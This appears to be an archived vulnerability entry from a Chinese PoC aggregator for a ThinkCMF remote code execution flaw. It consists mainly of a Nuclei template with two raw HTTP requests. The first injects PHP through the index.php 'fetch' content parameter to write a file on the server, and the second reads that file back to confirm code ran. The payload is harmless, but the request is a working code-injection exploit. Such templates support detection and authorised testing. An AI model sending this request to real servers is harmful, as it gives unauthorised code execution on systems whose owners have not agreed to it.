---
title: 'thinkcmf-rce: ThinkCMF - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkCMF
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkcmf/thinkcmf-rce.yaml
biupoc_url: https://poc.biu.life/ti/GQsipOEcBV9GGp_-Er9sc87mW5yHkiX95Pdaj_h8OAgNtsewq2oY-KGvF7n2mXub3XhedLhELTkk1b2etldClOOjLg
references:
- https://beaglesecurity.com/blog/vulnerability/thinkcmf-rce.html
- https://s4e.io/tools/thinkcmf-remote-code-execution
- https://github.com/bo1349/Thinkcmf_RCE
- https://github.com/z1un/thinkcmf-exp
- https://nvd.nist.gov/vuln/detail/CVE-2019-7580
- https://nvd.nist.gov/vuln/detail/CVE-2019-6713
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2020/CVE-2020-20601.yaml
- https://tracker.crowdsec.net/cves/CVE-2020-20601
- https://www.o2oxy.cn/2562.html
- https://app.opencve.io/cve/?vendor=thinkcmf
---

# thinkcmf-rce: ThinkCMF - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GQsipOEcBV9GGp_-Er9sc87mW5yHkiX95Pdaj_h8OAgNtsewq2oY-KGvF7n2mXub3XhedLhELTkk1b2etldClOOjLg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkCMF
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkCMF is susceptible to a remote code execution vulnerability.

## PoC

```yaml
id: thinkcmf-rce

info:
  name: ThinkCMF - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: ThinkCMF  is susceptible to a remote code execution vulnerability.
  reference:
    - https://www.freebuf.com/vuls/217586.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-94
  metadata:
    max-request: 2
  tags: thinkcmf,rce,intrusive,vuln

variables:
  string: "thinkcmf-rce"

http:
  - raw:
      - |
        GET /index.php?a=fetch&content={{url_encode('<?php file_put_contents(\"{{randstr}}.php\",\"<?php echo md5(\"{{string}}\");unlink(__FILE__);\");')}} HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /{{randstr}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body_2
        words:
          - '{{md5(string)}}'
# digest: 4a0a00473045022100ef3a79522efff394f3d1701a444eef19411579af92582b630b61262c88b022f8022050a112965fd5384b1bdfa94a665f5e03e5803e14887294da8ab3e7c3d1328a3d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_thinkcmf-rce-thinkcmf-remote-code-execution.yaml`](../../pocs/2025/2025_thinkcmf-rce-thinkcmf-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkcmf/thinkcmf-rce.yaml
- https://beaglesecurity.com/blog/vulnerability/thinkcmf-rce.html
- https://s4e.io/tools/thinkcmf-remote-code-execution
- https://github.com/bo1349/Thinkcmf_RCE
- https://github.com/z1un/thinkcmf-exp
- https://nvd.nist.gov/vuln/detail/CVE-2019-7580
- https://nvd.nist.gov/vuln/detail/CVE-2019-6713
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2020/CVE-2020-20601.yaml
- https://tracker.crowdsec.net/cves/CVE-2020-20601
- https://www.o2oxy.cn/2562.html
- https://app.opencve.io/cve/?vendor=thinkcmf
